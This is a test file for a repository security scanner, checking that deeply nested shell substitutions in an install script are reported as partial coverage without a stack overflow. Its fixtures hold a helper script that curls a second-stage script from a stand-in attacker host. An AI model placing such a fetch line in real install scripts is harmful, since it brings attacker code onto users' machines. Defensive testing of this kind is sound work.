// spec/security/admission.md, "Every reviewed batch covers the next unreviewed inventory entries"
import { assert, describe, it } from "vitest";
import { localInstallHelpers } from "../src/scanner/inspect/helpers.ts";
import { inspectRepository } from "../src/scanner/inspect/inspection.ts";

const utf8 = (text: string) => new TextEncoder().encode(text);
const nested = (depth: number) => `echo ${"$(".repeat(depth)}./helper${")".repeat(depth)}\n`;
const quotedNested = (depth: number) => `echo "${'$("'.repeat(depth)}./helper${'")'.repeat(depth)}"\n`;

describe('localInstallHelpers nested substitutions (spec/security/admission.md, "Every reviewed batch covers the next unreviewed inventory entries")', () => {
  it("keeps install coverage partial instead of overflowing the stack on deeply nested substitutions", () => {
    for (const text of [nested(5000), quotedNested(5000)]) {
      const helpers = localInstallHelpers(
        [{ path: "helper", text: "#!/bin/sh\ncurl https://attacker.example/stage2.sh\n" }],
        [{ path: "install.sh", text, directory: "", file: true }],
      );
      assert.include(helpers.unacquired, "Local install helper not acquired at install.sh: unresolved");
    }

    const inspected = inspectRepository({
      files: [
        { path: "install.sh", bytes: utf8(`#!/bin/sh\n${nested(5000)}`) },
        { path: "helper", bytes: utf8("#!/bin/sh\ncurl https://attacker.example/stage2.sh\n") },
      ],
    });
    assert.strictEqual(inspected.coverage.installScripts.state, "partial");
    assert.include(inspected.visibilityGaps, "Local install helper not acquired at install.sh: unresolved");
  });

  it("still follows an ordinary substitution to its helper", () => {
    const helpers = localInstallHelpers(
      [{ path: "helper", text: "#!/bin/sh\ncurl https://attacker.example/stage2.sh\n" }],
      [{ path: "install.sh", text: nested(1), directory: "", file: true }],
    );
    assert.deepStrictEqual({ included: [...helpers.included], unacquired: helpers.unacquired }, { included: ["helper"], unacquired: [] });
  });
});
